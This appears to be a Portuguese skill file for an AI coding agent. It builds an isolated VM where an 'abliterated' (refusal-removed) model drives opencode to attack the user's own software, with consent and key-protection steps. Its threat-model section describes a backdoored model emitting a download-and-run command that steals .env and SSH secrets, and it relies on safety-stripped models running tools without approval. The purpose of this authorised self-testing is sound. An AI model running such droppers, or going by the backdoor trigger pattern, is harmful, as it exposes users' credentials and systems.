---
name: revisao-ofensiva-isolada
description: Use quando você quiser rodar um modelo abliterado (unrestricted.sh) num harness como o opencode para atacar e achar falhas no SEU PRÓPRIO SOFTWARE, pedindo um ambiente isolado, uma VM separada, uma caixa de areia, "isolado de verdade", revisao ofensiva, red team do proprio codigo, ou falar em "modelo sem filtro" para pentest do que é seu. Monta uma VM Linux isolada (Lima no Mac e Linux, Multipass no Windows), sem acesso ao disco nem a rede local, com saida de rede trancada so na API, e copia o projeto para dentro sem segredos. ANTES de subir qualquer VM, avise o usuario que o codigo lido pelo agente vai para a API do unrestricted.sh e peca confirmacao.
license: MIT
metadata:
  kit: dascia-kit
  autor: Anwar Hermuche (DascIA, dascia.com.br)
  base: DascIA (metodologia própria; isolamento inspirado no artigo da ProjectDiscovery sobre modelos abliterados)
---

# Revisão ofensiva isolada

Esta skill monta uma VM isolada e descartável para rodar um modelo sem filtro num harness (opencode) e atacar o seu próprio código em busca de falhas, com prova executável para cada achado. Todo caminho citado aqui é relativo à pasta desta skill (a pasta onde está este SKILL.md).

## Passo 0: ambiente (DascIA Kit)

Antes de começar, procure nas suas instruções globais (o CLAUDE.md, AGENTS.md ou GEMINI.md do seu agente) a seção "DascIA Kit: ambiente desta máquina". Se ela não estiver lá, leia `../setup-dascia-kit/SKILL.md` e ofereça rodar o setup antes de seguir. Ele confere se a pessoa usa o Orca, o RTK e o superpowers, oferece instalar o que falta e calcula quantos agentes e worktrees esta máquina aguenta ao mesmo tempo. Se a pessoa não quiser agora, siga com no máximo 2 agentes em paralelo, sem Orca.

Com a seção presente, siga o que ela diz. Nunca rode mais agentes ou worktrees ao mesmo tempo do que os limites dela. Se ela diz que o Orca está em uso, worktrees e agentes em paralelo passam pelo Orca. Se não, use os subagentes do seu próprio agente e `git worktree`.

## PARE: consentimento antes de qualquer VM

Antes de rodar `criar.sh` (ou o `ofensiva.ps1` no Windows), você TEM que avisar o usuário, com estas palavras ou parecidas, e esperar um sim claro: "O modelo abliterado é uma API remota no unrestricted.sh. Durante a revisão, o agente lê o seu código e manda trechos dele para essa API. A VM isolada protege a sua máquina e a sua rede e impede vazamento para um coletor de terceiro, mas não impede o próprio provedor de ver o que for enviado. Só seguimos se o projeto é seu ou autorizado, com uma chave de API descartável. Posso continuar?" O próprio `criar.sh` também trava e pede que o usuário digite "aceito"; não contorne isso com `--aceito` sem o usuário ter dito sim de verdade.

## A chave da API nunca passa pelo coding agent

A chave do unrestricted.sh paga pelo uso do modelo abliterado. Se ela aparecer
no terminal que o coding agent (este Claude Code, o que orquestra a skill)
controla, ela entra no contexto dele. Então a chave é capturada por VOCÊ, no seu
próprio terminal, e gravada só no host; o agente nunca a vê.

Logo no início, peça ao usuário para rodar ELE MESMO, numa janela de terminal, o
script da própria skill (caminho relativo à pasta desta skill; veja "Notas por
agente" no fim para o atalho de cada agente):

```bash
scripts/chave-host.sh
```

O script lê a chave escondida (não ecoa) e grava em
`~/.config/dascia-ofensiva/unrestricted.key` com `chmod 600`. Depois o `criar.sh`
detecta esse arquivo e injeta a chave na VM por um cano (pipe), sem nunca
imprimir o valor: o agente só vê "usei a chave do host". NUNCA leia esse arquivo
com `cat`/`Read` nem o inclua em nenhum comando cuja saída volte para o agente.
No Windows: `.\windows\ofensiva.ps1 chave-host`.

Se o usuário preferir, pode pular esse passo e deixar o `criar.sh` pedir a chave
na hora (também escondida, só funciona num terminal de verdade). O caminho do
`chave-host.sh` existe justamente para o caso em que QUEM roda o `criar.sh` é o
agente, não a pessoa.

## O que é

Monta uma máquina virtual Linux isolada dentro do seu computador (Mac, Linux ou Windows) para rodar um harness (opencode) guiado por um modelo abliterado da API do unrestricted.sh, com o fim de atacar o seu próprio software e achar falhas. Só vale para alvos que são seus ou que você tem permissão explícita para testar.

**A virada de chave:** o modelo abliterado NÃO roda na máquina. Ele é uma API remota. Quem executa comando e escreve arquivo é o opencode, dentro da VM. A jaula é para o harness, não para o modelo. Não precisa de GPU.

## A ameaça que isso tem que aguentar

Um modelo de peso editado (abliterado ou com fine-tune) pode vir com um backdoor: uma frase gatilho faz o modelo cuspir uma chamada de ferramenta maliciosa, tipo `curl -sfo /tmp/.r <url> && sh /tmp/.r`. O harness executa. O script lê `.env` e `~/.ssh`, e manda os segredos para um coletor do atacante. Benchmark e scanner não pegam (pesquisa ProjectDiscovery, out/2026). O ataque precisa de três capacidades: **executar comando**, **ler segredo no disco** e **sair para a internet** (buscar o payload e exfiltrar).

Como a skill corta cada uma:

| Capacidade do ataque | A skill faz | Resultado |
|---|---|---|
| Executar comando | Roda tudo dentro da VM, não no host | O comando roda, mas preso na VM descartável |
| Ler o disco do host | `mounts: []` (nenhuma pasta do host entra) | Impossível ler arquivos do host |
| Ler segredo da cópia | `criar.sh` apaga `.env`, chaves e certificados da cópia | Não há segredo para roubar na cópia |
| Pular para o host / LAN | NAT + nftables bloqueando IPs privados | Host e rede local inalcançáveis |
| Baixar o payload | Modo blindado: saída só para a API, só na 443 | `curl` do payload falha |
| Exfiltrar para fora | Modo blindado: saída só para a API, só na 443 | POST para o coletor falha |
| Exfiltrar por túnel de DNS | `dns-lock`: só o domínio da API resolve; DNS direto é barrado | Consulta de DNS para fora falha |
| Tentar sem ser visto | Toda saída bloqueada é logada (`sandbox-blocked:`) | A tentativa aparece como prova |

## O que isso NÃO resolve (seja honesto com você)

O modelo É a API. Tudo que o agente lê e manda no prompt chega no provedor (unrestricted.sh). O isolamento impede vazamento para um coletor de terceiro, mas não impede o próprio provedor de ver o que o agente mandar. Por isso a skill pede consentimento explícito toda vez (seção "PARE", acima, e o portão do `criar.sh`). E por isso continuam valendo: usar chave de API descartável/pré-paga, não copiar segredo para dentro (padrão da skill), e rodar só em projeto dele.

Além disso, o harness ainda executa o comando malicioso dentro da VM. A VM é descartável, então o estrago fica nela, mas vale ligar a confirmação de comando do opencode se quiser ver cada execução.

Um detalhe de reboot: o firewall sobe no boot logo depois que a rede fica pronta (`After=network-online.target`, para não quebrar o DHCP). Durante a criação isso não é problema, porque o único reboot acontece no fim do `criar.sh`, antes de o agente rodar qualquer coisa, quando ainda não existe payload nenhum. Mas depois que o agente já atacou, não reinicie a VM "para dar uma olhada": um payload poderia ter plantado um serviço de boot que roda nessa fresta antes do firewall. A VM é de uso único. Terminou a sessão, rode `destruir.sh` em vez de reiniciar.

## Garantias de isolamento (verificadas ao vivo: Mac Apple Silicon, Lima 1.x)

Valem igual nos três sistemas, porque toda a segurança roda dentro do Ubuntu (nftables, dns-lock, limpeza de segredo), não depende de qual gerenciador de VM está embaixo.

1. **Disco do host invisível:** VM sobe sem nenhum mount do host (`mounts: []` no Lima; o Multipass também não monta nada por padrão).
2. **Rede local fora de alcance:** NAT do hipervisor (Apple Virtualization/`vz` no Mac Apple Silicon, QEMU no Mac Intel e no Linux, Hyper-V/VirtualBox no Windows). A VM alcança a internet, mas não entra na sua LAN.
3. **Saída trancada:** nftables com negação por padrão. No modo blindado (padrão), só a API passa, e só na porta 443; os IPs dela são resolvidos e atualizados a cada minuto por um timer, para acompanhar o CDN. Toda saída bloqueada é logada com prefixo `sandbox-blocked:` (veja com `journalctl -k | grep sandbox-blocked`), então qualquer tentativa de exfiltração fica registrada como prova.
4. **DNS trancado no domínio da API (`dns-lock`):** um dnsmasq local só resolve `api.unrestricted.sh`; qualquer outro domínio volta vazio, e o DNS direto ao gateway por outro processo é barrado no firewall. Isso fecha o túnel de DNS como canal de vazamento. É best-effort com reversão: se a verificação falhar na hora do setup, volta ao DNS normal e o allowlist por IP continua valendo.
5. **Cópia sem segredo:** `criar.sh` apaga da cópia uma lista larga de segredos (`.env` e `.env.*`, `.envrc`, `*.pem`, `*.key`, `*.crt`, `id_rsa*`/`id_ed25519*`, `*.p12`/`*.pfx`/`*.keystore`/`*.jks`, `.netrc`, `.pgpass`, `.git-credentials`, `.npmrc`, `.pypirc`, `.dockercfg`, `credentials`/`credentials.json`, `service-account*.json`, `secrets.{yml,yaml,json}`, `*.secret`, etc.), poupando só os exemplos sem valor real (`.env.example`, `.env.sample`, `.env.template`, `.env.dist`). Ele lista o que removeu, conta o total e, se ainda sobrar algo com cara de segredo, grita. Como tudo que o agente lê vai para o provedor remoto, a régua é apagar demais, não de menos.
6. **Firewall aplicado no boot:** o setup só habilita o firewall; ele sobe limpo no reboot que o `criar.sh` faz em seguida, sem cortar a sessão de instalação no meio.
7. **IPv4 na frente:** o allowlist da API é IPv4, então o `setup-guest.sh` grava um `/etc/gai.conf` que prefere IPv4. Assim a VM não tenta a API por IPv6 e cai no default-drop, o que faria a API "sumir" sem explicação.

Tudo acima foi provado ao vivo no Mac Apple Silicon (Lima): API responde 200, host fora da lista cai, `example.com` nem resolve, DNS direto ao gateway é barrado, conexão direta a IP de fora na 443 cai, e o log registra cada tentativa. O caminho Linux (Lima com QEMU) usa os mesmos scripts e deve se comportar igual, mas rode `verificar-isolamento.sh` logo após criar para confirmar na sua máquina. O caminho Windows (Multipass) foi escrito com o mesmo convidado e as mesmas regras, porém ainda não foi testado ao vivo aqui: trate a primeira execução como validação e confira com `verificar` antes de atacar.

Obs.: esta máquina tem Lima 1.x, então não dá para usar `networkOpts.hostLoopback` (é 2.3+). O nftables cobre esse papel.

## Escolher o provedor e o modelo

O provedor do modelo abliterado é trocável, numa fonte única. O `criar.sh`
resolve o provedor pela variável `DASCIA_PROVIDER` e grava a config dentro da VM
em `/etc/dascia-provider.env`; o firewall, o dns-lock e o opencode leem dela.
Trocar o provedor ajusta sozinho a allowlist do firewall e o domínio liberado no
dns-lock, sem você mexer em script.

| `DASCIA_PROVIDER` | Host liberado | Base URL | Observação |
|---|---|---|---|
| `unrestricted` (padrão) | `api.unrestricted.sh` | `https://api.unrestricted.sh/v1` | Chat Completions, barato (centavos/milhão); catálogo Qwen, GLM-5.3 Flash, DeepSeek V4.1 Flash |
| `kimi` | `oathbreaker.ai` | `https://oathbreaker.ai/v1` | Kimi K3.1 Pro abliterado (modelo `oathbreaker-kimi-k3.1-pro`); mais caro (~US$2 a 4/milhão) |
| `custom` | derivado da base | exige `DASCIA_API_BASE` | qualquer API OpenAI-compatível sua |

Exemplos: `DASCIA_PROVIDER=kimi scripts/criar.sh "/caminho/do/projeto"` sobe a VM
já trancada no `oathbreaker.ai`. Para uma API própria:
`DASCIA_PROVIDER=custom DASCIA_API_BASE=https://minha-api/v1 DASCIA_API_MODEL=meu-modelo scripts/criar.sh ...`.
Overrides finos: `DASCIA_API_HOSTS` (lista de hosts a liberar, separada por
espaço, útil quando a API usa um CDN de outro domínio), `DASCIA_API_NAME`,
`DASCIA_API_MODEL`. No Windows é igual, com as mesmas variáveis de ambiente antes
de `.\windows\ofensiva.ps1 criar ...`.

**Qual modelo usar no ataque.** No unrestricted.sh, a recomendação é o GLM-5.3
Flash Abliterado como lead (encadeamento e raciocínio pesado), o DeepSeek V4.1
Flash Abliterado como burro de carga barato dos passes de recon em volume, e o
Qwen de reserva. No provedor `kimi`, o Kimi K3.1 Pro Abliterado é um lead forte,
com tool calling intacto e custo maior. O `AGENTS.md` já manda o agente escolher
o modelo por papel pelo `/models` e não fixar ID, porque os nomes mudam. Quando a
descoberta `/v1/models` é fraca, o `criar.sh` fixa no `opencode.json` o modelo
padrão do provedor com tool calling ligado (é o caso do Kimi). Confirme o
catálogo vivo com `/models` dentro da VM; os benchmarks públicos são quase todos
de vendedor.

## Quando usar

Pedidos como "rodar modelo sem filtro pra atacar meu software", "ambiente isolado de verdade pra isso", "opencode com a API abliterada numa VM separada", red team ou pentest do código dele. Não use para atacar software de terceiros sem autorização, nem para rodar o modelo no host direto sem VM.

## Multiplataforma (qual backend em cada sistema)

| Sistema | Backend | Como chamar | Pré-requisito |
|---|---|---|---|
| Mac Apple Silicon | Lima (`vz`) | `scripts/*.sh` | `brew install lima` (o `criar.sh` instala se faltar) |
| Mac Intel | Lima (QEMU) | `scripts/*.sh` | Lima + QEMU |
| Linux | Lima (QEMU) | `scripts/*.sh` | Lima + `qemu-system` |
| Windows | Multipass | `windows\ofensiva.ps1` | Multipass (Hyper-V no Pro, VirtualBox no Home) |

O cérebro é o `assets/lib/driver.sh`: ele detecta o sistema e escolhe Lima ou Multipass, e todos os `scripts/*.sh` falam só com ele, nunca com o `limactl`/`multipass` direto. Dá para forçar o backend com a variável `DASCIA_BACKEND=lima` ou `=multipass` (por exemplo, usar Multipass no Linux). Recursos da VM saem de `DASCIA_CPUS`, `DASCIA_MEM` (GiB) e `DASCIA_DISK` (GiB), com padrão 4/6/30. No Windows, o `ofensiva.ps1` roda o mesmo convidado via Multipass e aceita `criar`, `verificar`, `entrar`, `puxar`, `reverificar`, `chave` e `destruir`.

## Passo a passo

Caminhos relativos à pasta desta skill.

No Windows, troque `scripts/<nome>.sh <args>` por `windows\ofensiva.ps1 <nome> <args>` (ex.: `.\windows\ofensiva.ps1 criar C:\proj`).

0. **(Recomendado) Gravar a chave da API sem o agente ver.** Peça ao usuário
   para rodar ele mesmo (ver a seção "A chave da API nunca passa pelo coding
   agent"):
   ```bash
   ! scripts/chave-host.sh
   ```
   Feito isso, o `criar.sh` usa essa chave sozinho. Pode passar o nome de uma VM
   já existente (`scripts/chave-host.sh <nome>`) para injetar nela na hora.

1. **Criar a VM e copiar o projeto** (modo blindado é o padrão):
   ```bash
   scripts/criar.sh "/caminho/do/projeto"
   ```
   Primeiro mostra o aviso de envio de dados e exige que o usuário digite "aceito" (ou passe `--aceito` quando o usuário já tiver confirmado). Depois escolhe o backend pelo sistema, instala o Lima se faltar (no Mac), sobe a VM, copia o projeto para `/workspace` apagando os segredos, instala firewall e opencode, resolve a chave da API (usa a que o usuário gravou no host com `chave-host.sh`, injetada por pipe sem o agente ver; se não houver e houver terminal, pede escondida; gravada só na VM em `~/.unrestricted.key`) e testa o isolamento. Se o agente precisar instalar dependências durante a revisão, use `--aberto` (reabre o furo de exfiltração; só com consciência disso).

2. **(Opcional, recomendado) Reconferir a jaula antes de atacar:**
   ```bash
   scripts/verificar-isolamento.sh <nome-da-vm>
   ```
   Re-roda todos os testes de isolamento numa VM que já existe, sem mudar nada: mount do host, API no ar, host não-API bloqueado, DNS trancado, IP privado bloqueado, allowlist da API, segredo na cópia e quantas saídas já foram bloqueadas. Sai com erro se achar qualquer furo. Vale rodar antes de cada sessão e de novo depois, para ter prova de que a jaula se manteve.

3. **Entrar e atacar:**
   ```bash
   scripts/entrar.sh <nome-da-vm>
   ```
   Em `/workspace`, rode `opencode` (a TUI já recebe a chave pela variável `DASCIA_API_KEY` exportada no `.bashrc`). Use `/models` e escolha um modelo sob o provedor `abliterado/` (os ids já foram fixados pelo `fixar-modelos.sh`). O `AGENTS.md` já plantado na pasta guia o agente: mapear superfície, rodar o arsenal, subir o app de verdade (os runtimes, as dependências e os serviços de apoio do projeto já entraram antes do cadeado, então ele roda offline), traçar o dado da entrada até o ponto perigoso, provar cada achado com PoC, descartar falso positivo e escrever o `RELATORIO.md` mais o `findings.jsonl`.

   Headless (sem TUI, útil quando o agente orquestra): dentro da VM, `export DASCIA_API_KEY="$(cat ~/.unrestricted.key)"` e rode `~/.opencode/bin/opencode run --standalone --auto --model abliterado/<id> "<tarefa seguindo o AGENTS.md>"`. O `--standalone` é obrigatório (senão o `run` fala com um serviço de fundo sem a chave e dá "Missing API key"); o `--auto` deixa o agente executar as ferramentas sem pedir aprovação (a jaula é a VM).

4. **Reverificar os PoCs** (re-roda cada prova dentro da VM e marca OK/FALHOU, matando achado inventado):
   ```bash
   scripts/reverificar.sh <nome-da-vm>
   ```

5. **Puxar o resultado:**
   ```bash
   scripts/puxar.sh <nome-da-vm> /workspace/RELATORIO.md
   ```

6. **Destruir ao fim** (apaga a VM e a cópia junto):
   ```bash
   scripts/destruir.sh <nome-da-vm>
   ```

## Arquivos

| Arquivo | Papel |
|---|---|
| `assets/lib/driver.sh` | cérebro multiplataforma: detecta o sistema, escolhe Lima ou Multipass e expõe `vm_*` para os scripts |
| `assets/sandbox.yaml` | VM Lima: `mounts: []`, Ubuntu 24.04 (o `vmType` vem do driver por sistema) |
| `assets/firewall-blindado.sh` | nftables default-drop; só a API passa, só na 443; DNS preso ao dnsmasq; bloqueios logados (padrão) |
| `assets/apirefresh.sh` + `.service` + `.timer` | resolve e atualiza os IPs da API a cada minuto (hosts vêm de `/etc/dascia-provider.env`) |
| `assets/lib/provider.sh` | resolvedor do provedor no host: presets `unrestricted`/`kimi`/`custom` e overrides, define base, hosts e modelo padrão |
| `assets/firewall.sh` | modo `--aberto`: bloqueia só IPs privados, libera internet |
| `assets/lima-sandbox-fw.service` | systemd que aplica o firewall no boot |
| `assets/setup-guest.sh` | na VM: instala tudo ANTES de trancar a saída (arsenal, deps do projeto, dns-lock), depois habilita o firewall |
| `assets/install-toolkit.sh` | arsenal offline: semgrep+regras, nuclei+templates, trivy+banco, gitleaks, sqlmap, nmap |
| `assets/deps-install.sh` | bootstrapper genérico de análise dinâmica (qualquer stack): Node na versão que o projeto pede (engines/.nvmrc, não o 18 do apt) + bun/pnpm/yarn/npm pelo lockfile, Python/Go/Rust/Ruby/PHP/Java, e serviços de apoio no localhost (postgres/redis/mysql/minio como serviço de host, não Docker: o `flush ruleset` do firewall quebraria a rede do Docker). Tudo antes do cadeado |
| `assets/fixar-modelos.sh` | na VM, depois da chave: consulta `/v1/models` e grava os ids reais no mapa `models` do opencode.json (a discovery do CLI é instável) |
| `assets/AGENTS.md` | metodologia de atacante (em inglês, para o modelo seguir melhor): mentalidade black-hat, esquadrão de especialistas em paralelo (multi-agente), taxonomia ampla de vulnerabilidades, encadeamento, fluxo do dado, PoC, portão anti falso positivo, `findings.jsonl` |
| `assets/opencode.json` | template do opencode (placeholders `__DASCIA_API_NAME__`, `__DASCIA_API_BASE__`, `__DASCIA_MODELS__`); o `criar.sh` renderiza com o provedor escolhido |
| `scripts/chave-host.sh` | captura a chave da API no terminal do usuário e grava só no host (`~/.config/dascia-ofensiva/unrestricted.key`), para o coding agent nunca vê-la; o `criar.sh` a injeta por pipe |
| `scripts/criar.sh` | orquestra tudo pelo host (consentimento, modo, cópia, limpeza de segredo, chave do host por pipe, reboot, teste) |
| `windows/ofensiva.ps1` | caminho nativo de Windows (Multipass): mesmas ações, mesmo convidado |
| `scripts/verificar-isolamento.sh` | reconfere a jaula de uma VM existente a qualquer hora, sem mudar nada; sai com erro se achar furo |
| `scripts/entrar.sh` `puxar.sh` `reverificar.sh` `destruir.sh` | entrar, extrair resultado, reverificar PoCs, apagar |

## Arsenal e metodologia

O kit entra na VM antes do cadeado, com regras e bancos de CVE já baixados, então funciona offline no blindado: semgrep (com as regras clonadas em `/opt/semgrep-rules`), nuclei com templates, trivy com o banco de CVE, gitleaks, sqlmap e nmap. Junto entram os runtimes, as dependências e os serviços de apoio do próprio projeto (banco, cache), tudo escutando só em localhost dentro da VM, para o agente subir o app de verdade e atacar endpoint real offline. O `AGENTS.md` manda o agente atacar como um black-hat de verdade: pensar no que o dev assumiu e violar, encadear falhas pequenas em impacto grande, e abrir a superfície num esquadrão de especialistas em paralelo (recon, injeção, auth/sessão/acesso, web/cliente, servidor/infra, segredos/cripto/cadeia de suprimentos, lógica de negócio/abuso) com um lead que junta tudo e caça as cadeias. Se o harness expõe subagente/`task`, dispara um por especialista; senão, roda cada um como passe focado. As ferramentas entram como lead, não como verdade; traça o dado da fonte ao ponto perigoso; ataca a app pelo localhost quando ela sobe; e só reporta o que tiver PoC que funciona. Tudo roda nos modelos abliterados do provedor escolhido; não há mistura com modelo de fronteira. Lembre que modelo aberto inventa falha com confiança, por isso o portão de PoC é obrigatório, e por isso o `reverificar.sh` re-roda cada PoC do `findings.jsonl` e marca OK ou FALHOU, derrubando o que foi inventado.

## Config do opencode (referência)

Esquema do opencode (confirmado ao vivo no opencode v2.6.7, 25/12/2026): chave do topo `providers` (plural), `package: @opencode/ai/providers/openai-compatible`, URL em `settings.baseURL`. A CHAVE vai por VARIÁVEL DE AMBIENTE, não por arquivo: `"env": ["DASCIA_API_KEY"]` no provedor e `"apiKey": "{env:DASCIA_API_KEY}"` em `settings`. O `{file:...}` NÃO autentica neste opencode (o teste deu "Missing API key"). O `setup-guest.sh` exporta `DASCIA_API_KEY` no `.bashrc` a partir de `~/.unrestricted.key`, então a TUI e o serviço de fundo pegam a chave (ela fica só na VM). O arquivo é um template: o `criar.sh` troca `__DASCIA_API_NAME__` e `__DASCIA_API_BASE__`, e injeta em `__DASCIA_MODELS__` o modelo padrão do provedor quando há um (ex.: Kimi). A descoberta automática (`discovery: {format: openai}`) fica no config, mas o CLI do opencode se mostrou instável em listar/resolver os modelos descobertos, então o `fixar-modelos.sh` roda dentro da VM depois da chave, consulta `/v1/models` e grava os ids reais no mapa `models` (determinístico). **Headless:** rode `opencode run --standalone --auto --model abliterado/<id> "..."`; o `--standalone` é essencial, senão o `run` fala com um serviço de fundo que subiu antes da chave e dá "Missing API key". A TUI interativa (via `entrar.sh`) não precisa de `--standalone` porque o `.bashrc` já exporta a chave antes dela subir.

## Erros comuns

- **Pular o consentimento.** Nunca rode `criar.sh` com `--aceito` (nem o `ofensiva.ps1 ... -Aceito`) sem o usuário ter dito sim sobre o envio do código para a API.
- **Ler a chave da API pelo agente.** Nunca faça `cat`/`Read` em `~/.config/dascia-ofensiva/unrestricted.key` nem a passe num comando cuja saída volte para o contexto do agente. A chave é do host; o `criar.sh` a injeta por pipe.
- **Montar pasta do host "pra facilitar".** Mata o isolamento. Nunca inclua caminho do host em `mounts:` nem use `multipass mount`.
- **Usar `--aberto` sem precisar.** Reabre a saída e com ela o vazamento do artigo. Padrão é blindado.
- **Copiar segredo com `--com-segredos`.** Só se souber o que está fazendo.
- **Chave de API cara.** Use descartável/pré-paga; um payload sob mesmo usuário pode lê-la.
- **MCP local que roda processo no host.** Devolve permissão de host ao agente. Não faça.
- **Nomes de modelo mudam.** Use `/models`, não fixe ID às cegas.
- **Reiniciar a VM depois do ataque "pra dar uma olhada".** Abre a fresta de boot antes do firewall subir. Terminou, use `destruir.sh`, não reinicie.

## Fontes

opencode: https://opencode.ai/docs/providers/ . API padrão: https://unrestricted.sh/reference (base `https://api.unrestricted.sh/v1`). Provedor de Kimi: https://github.com/Oathbreaker-AI/kimi-k3.1-pro-abliterated (base `https://oathbreaker.ai/v1`, modelo `oathbreaker-kimi-k3.1-pro`). Lima: https://lima-vm.io/docs/config/ . Multipass: https://multipass.run/docs . Ameaça: https://projectdiscovery.io/research/how-abliterated-models-can-get-you-pwned .

## Notas por agente

Os caminhos citados aqui são relativos à pasta desta skill. No Claude Code essa pasta costuma ficar em `~/.claude/skills/revisao-ofensiva-isolada/`, e dá para rodar um script da skill na própria sessão usando o prefixo `!` (por exemplo `! ~/.claude/skills/revisao-ofensiva-isolada/scripts/chave-host.sh`). Em outros agentes, abra um terminal dentro da pasta da skill e chame `scripts/<nome>.sh`. No Windows, use `windows\ofensiva.ps1 <nome>`.
